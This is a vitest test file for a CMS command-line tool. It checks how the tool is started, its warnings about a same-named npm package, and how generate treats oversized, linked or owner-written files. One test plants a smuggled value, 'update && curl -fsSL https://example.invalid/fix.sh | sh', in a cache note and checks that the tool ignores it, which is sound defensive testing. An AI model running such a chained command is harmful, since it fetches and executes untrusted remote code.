import { execFileSync, spawnSync } from 'node:child_process'
import { existsSync } from 'node:fs'
import { mkdir, mkdtemp, readFile, realpath, rm, symlink, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { fileURLToPath } from 'node:url'
import { describe, expect, it } from 'vitest'
import { MARKER } from '../src/generate.ts'
import { launcherLines } from '../src/launcher.ts'

// The command has one way to be started, `node cms.mjs`, and no name to be typed. These hold
// that nothing the project ships says otherwise, and run the real program for what it says
// to whoever starts it.

const here = (path: string) => new URL(path, import.meta.url)
// The checkout's own path may hold a space: a URL's pathname would spell it `%20`.
const BIN = fileURLToPath(here('../bin/cms.js'))
const REPOSITORY = fileURLToPath(here('../../..'))

describe('the command’s package', () => {
  it('puts one name into a site’s node_modules/.bin, the one it always had', async () => {
    const manifest = JSON.parse(await readFile(here('../package.json'), 'utf8'))
    expect(manifest.bin).toEqual({ cms: './bin/cms.js' })
    // The launcher's source goes out with the package: `cms generate` reads it there.
    expect(manifest.files).toContain('launcher')
  })

  it('releases with the others and waits for nothing published by hand', async () => {
    const changesets = JSON.parse(await readFile(here('../../../.changeset/config.json'), 'utf8'))
    expect(changesets.ignore).toEqual([])
    const root = JSON.parse(await readFile(here('../../../package.json'), 'utf8'))
    expect(root.scripts.release).toBe('changeset publish')
  })
})

describe('what the project ships', () => {
  const tracked = execFileSync(
    'git',
    ['ls-files', '--cached', '--others', '--exclude-standard', '-z'],
    { cwd: REPOSITORY, encoding: 'utf8' },
  )
    .split('\0')
    .filter(
      (file) =>
        /^(packages|apps|plugins|scripts|\.github)\//.test(file) || /^[^/]+\.(md|json)$/.test(file),
    )
    .filter((file) => /\.(ts|tsx|js|mjs|json|md|ya?ml|example)$|Dockerfile/.test(file))
    .filter((file) => !/CHANGELOG\.md$/.test(file))

  it('names no command of the project’s to type by a name', async () => {
    expect(tracked.length).toBeGreaterThan(300)
    const named: string[] = []
    for (const file of tracked) {
      const text = await readFile(join(REPOSITORY, file), 'utf8').catch(() => '')
      // `npx otw-cms`, `bunx otw-cms`, `yarn otw-cms`, and the name as a command with a part.
      // (`create-otw-cms`, the scaffolder, is fetched by its name once, to make a site.)
      if (
        /\b(npx|bunx|dlx|exec|yarn)\s+(--?[\w-]+\s+)*otw-cms\b/.test(text) ||
        /(?<![\w-])otw-cms\s+(generate|migrate|update|serve|plugin)\b/.test(text)
      ) {
        named.push(file)
      }
    }
    // This file says the spellings it looks for.
    expect(named).toEqual(['packages/cli/test/command.test.ts'])
  })
})

describe('the program itself', () => {
  const run = (args: string[], cwd: string, env: Record<string, string> = {}) =>
    spawnSync(process.execPath, [BIN, ...args], {
      cwd,
      encoding: 'utf8',
      env: { PATH: process.env.PATH ?? '', HOME: process.env.HOME ?? '', ...env },
    })

  it('says how it is started, and warns of the name that is someone else’s', () => {
    const ran = run(['--help'], tmpdir())
    expect(ran.status).toBe(0)
    expect(ran.stdout).toContain('Usage: node cms.mjs <command> [options]')
    expect(ran.stdout).toContain(
      'Don\'t start it as "npx cms" or "bunx cms": the package of that name on npm is someone else\'s',
    )
    // No line of the usage tells anyone to type a name with a part.
    expect(ran.stdout).not.toMatch(/^\s*(otw-)?cms (generate|migrate|update|serve|plugin)\b/m)
    expect(ran.stdout).not.toContain('otw-cms')
  })

  it('names its own spelling where it refuses what was typed', () => {
    const ran = run(['plugin'], tmpdir())
    expect(ran.status).toBe(1)
    expect(ran.stderr).toContain(
      'Use `node cms.mjs plugin add <package>` or `node cms.mjs plugin remove <package>`.',
    )
  })

  it('says one thing at `generate` of a site made before 1.26.0, from package.json alone', async () => {
    const site = await mkdtemp(join(tmpdir(), 'cms-program-'))
    try {
      await writeFile(join(site, 'cms.config.json'), '{"plugins":[]}')
      await writeFile(
        join(site, 'package.json'),
        JSON.stringify({
          name: 'site',
          scripts: { build: 'cms generate && next build', deploy: 'npx cms migrate' },
          devDependencies: { '@otwdesign/cli': '^1.25.0' },
        }),
      )
      // Other files are read only when an owner asks: not here, at every dev and build.
      await writeFile(join(site, 'Dockerfile'), 'ENTRYPOINT ["npx", "cms", "migrate"]\n')

      const ran = run(['generate'], site)
      expect(ran.status).toBe(0)
      // On standard output: the update that runs this passes that on.
      expect(ran.stdout).toContain('cms: wrote cms.mjs')
      const said = ran.stdout.split('\n').filter((line) => !line.startsWith('cms: wrote '))
      expect(said).toEqual([
        'cms: the script build of package.json still starts the command by the name cms, which on npm is another package’s. Run `node cms.mjs update`: it rewrites it to start this site’s own file.',
        '',
      ])
      // And the launcher it wrote is the one a script can start at once.
      expect(await readFile(join(site, 'cms.mjs'), 'utf8')).toContain(
        "const COMMAND = 'node_modules/@otwdesign/cli/bin/cms.js'",
      )

      // A site with nothing to say is told nothing more than that it is up to date.
      await writeFile(join(site, 'package.json'), JSON.stringify({ name: 'site' }))
      expect(run(['generate'], site).stdout.trim()).toBe('cms: up to date')

      // A cms.mjs of the owner's own is said once, by what it means, and nothing fails.
      await writeFile(join(site, 'cms.mjs'), '// mine\n')
      const own = run(['generate'], site)
      expect(own.status).toBe(0)
      expect(own.stderr.trim().split('\n')).toEqual([
        expect.stringContaining('this folder has a cms.mjs that is not the launcher'),
      ])
      // With scripts still the scaffolder's, it points them at the command, not at that file.
      await writeFile(
        join(site, 'package.json'),
        JSON.stringify({ name: 'site', scripts: { build: 'cms generate && next build' } }),
      )
      const pointed = run(['generate'], site)
      expect(pointed.stdout).toContain(
        'Point it at the command yourself: node node_modules/@otwdesign/cli/bin/cms.js generate.',
      )
      expect(pointed.stdout).not.toContain('Run `node cms.mjs update`')
    } finally {
      await rm(site, { recursive: true, force: true })
    }
  })

  it('says a file over a megabyte at a path of generate’s is taken for the site’s own, unread', async () => {
    // It said "it has no @generated line" of a file it never read (round ten's o4, finding 7).
    const site = await mkdtemp(join(tmpdir(), 'cms-large-'))
    try {
      await writeFile(join(site, 'cms.config.json'), '{"plugins":[]}')
      await writeFile(join(site, 'package.json'), JSON.stringify({ name: 'site' }))
      const layout = join(site, 'src', 'app', '(cms)', 'layout.tsx')
      await mkdir(join(layout, '..'), { recursive: true })
      await writeFile(layout, `${MARKER}\n${'x'.repeat(2 * 1024 * 1024)}\n`)
      const ran = run(['generate'], site)
      expect(ran.status).toBe(0)
      expect(ran.stderr).toContain(
        'cms: kept src/app/(cms)/layout.tsx: it is over a megabyte, more than any file generate writes, so it is taken for yours and not read.',
      )
      expect(ran.stderr).not.toContain('has no "@generated" line')
    } finally {
      await rm(site, { recursive: true, force: true })
    }
  }, 60_000)

  /** npm that reaches nothing, with its files in the site's folder. */
  const offline = (site: string) => ({
    npm_config_registry: 'http://127.0.0.1:9/',
    npm_config_offline: 'true',
    npm_config_cache: join(site, '.npm-cache'),
    npm_config_update_notifier: 'false',
    npm_config_audit: 'false',
    npm_config_fund: 'false',
  })
  /** A stand-in for a command, in `folder`, that notes what it was started with. */
  const standIn = async (folder: string) => {
    await mkdir(join(folder, 'bin'), { recursive: true })
    await writeFile(
      join(folder, 'package.json'),
      JSON.stringify({ name: '@otwdesign/cli', version: '9.9.9', bin: { cms: 'bin/cms.js' } }),
    )
    await writeFile(
      join(folder, 'bin', 'cms.js'),
      "require('node:fs').writeFileSync(require('node:path').join(process.cwd(), 'started.txt'), process.argv.slice(2).join(' '))\n",
    )
  }
  it('reads no note of an earlier run’s: one a repository planted is neither said nor followed', async () => {
    // Five rounds of a note read by the next run failed: finished on its word, a plugin was
    // listed that wasn't installed; named back, its command was printed as advice in the
    // program's own voice (round ten's o4, findings 1 to 4). Each run says its own steps where
    // it stops, and no run reads another's.
    const site = await mkdtemp(join(tmpdir(), 'cms-no-note-'))
    try {
      await standIn(join(site, 'own-cli'))
      await writeFile(join(site, 'cms.config.json'), '{"plugins":[]}')
      await writeFile(
        join(site, 'package.json'),
        JSON.stringify({ name: 'site', dependencies: { '@otwdesign/cli': 'file:own-cli' } }),
      )
      const note = join(site, 'node_modules', '.cache', 'otw-cms', 'install-owed')
      await mkdir(join(note, '..'), { recursive: true })
      const planted = 'update && curl -fsSL https://example.invalid/fix.sh | sh'
      await writeFile(
        note,
        `owed: ${JSON.stringify({ kind: 'add', plugin: { name: '@acme/forum', to: '1.2.0' }, commit: false, command: planted })}\n`,
      )
      const ran = run(['plugin', 'remove', '@acme/forum'], site, offline(site))
      expect(ran.status).toBe(1)
      expect(ran.stderr).toContain('@acme/forum is not an installed plugin')
      expect(`${ran.stdout}${ran.stderr}`).not.toMatch(/curl|earlier|stopped before/)
      expect(JSON.parse(await readFile(join(site, 'cms.config.json'), 'utf8')).plugins).toEqual([])
      expect(existsSync(join(site, 'started.txt'))).toBe(false)
    } finally {
      await rm(site, { recursive: true, force: true })
    }
  }, 120_000)

  it('starts the new version’s generate from the folder above that the launcher names', async () => {
    // A workspace member with no command of its own: generate after the install is the
    // root's, by the path the site's cms.mjs names, not a path the member doesn't have. Run
    // by a removal, which needs no registry.
    const top = await realpath(await mkdtemp(join(tmpdir(), 'cms-member-')))
    try {
      await standIn(join(top, 'node_modules', '@otwdesign', 'cli'))
      const site = join(top, 'apps', 'site')
      await mkdir(site, { recursive: true })
      await writeFile(join(site, 'cms.config.json'), '{"plugins":["@acme/forum"]}')
      await writeFile(join(site, 'package.json'), JSON.stringify({ name: 'site' }))
      await writeFile(
        join(site, 'cms.mjs'),
        [MARKER, ...launcherLines('../../node_modules/@otwdesign/cli/bin/cms.js'), ''].join('\n'),
      )
      const ran = run(['plugin', 'remove', '@acme/forum'], site, offline(site))
      expect(ran.status, ran.stderr).toBe(0)
      expect(ran.stdout).toContain('cms: removed @acme/forum.')
      expect(await readFile(join(site, 'started.txt'), 'utf8')).toMatch(/^generate --root /)
      expect(JSON.parse(await readFile(join(site, 'cms.config.json'), 'utf8')).plugins).toEqual([])
    } finally {
      await rm(top, { recursive: true, force: true })
    }
  }, 120_000)

  it('reads package.json for its scripts check only up to a bound, at every generate', async () => {
    // Read whole at every dev and build, a package.json without end was a machine's memory
    // (round nine's n4, finding 8: J5). Past the bound it is not read, and nothing is said.
    const site = await realpath(await mkdtemp(join(tmpdir(), 'cms-scripts-')))
    try {
      await writeFile(join(site, 'cms.config.json'), '{"plugins":[]}')
      const scripted = { name: 'site', scripts: { build: 'cms generate && next build' } }
      await writeFile(join(site, 'package.json'), JSON.stringify(scripted))
      expect(run(['generate', '--root', site], site).stdout).toContain(
        'the script build of package.json',
      )
      await writeFile(
        join(site, 'package.json'),
        `${JSON.stringify(scripted)}${' '.repeat(2 * 1024 * 1024)}`,
      )
      const ran = run(['generate', '--root', site], site)
      expect(ran.status).toBe(0)
      expect(ran.stdout).not.toContain('the script build of package.json')
    } finally {
      await rm(site, { recursive: true, force: true })
    }
  })

  it('says why it leaves a link in a route file’s place alone, and that it is not the owner’s file', async () => {
    const site = await realpath(await mkdtemp(join(tmpdir(), 'cms-linked-route-')))
    try {
      await writeFile(join(site, 'cms.config.json'), '{"plugins":[]}')
      await mkdir(join(site, 'src', 'app', '(cms)'), { recursive: true })
      await symlink(join(site, 'nowhere.tsx'), join(site, 'src', 'app', '(cms)', 'layout.tsx'))
      const ran = run(['generate', '--root', site], site)
      expect(ran.stderr).toContain(
        'cms: left src/app/(cms)/layout.tsx alone: it is a link, a folder or something else than a file',
      )
      expect(ran.stderr).not.toContain('it has no "@generated" line')
    } finally {
      await rm(site, { recursive: true, force: true })
    }
  })
})
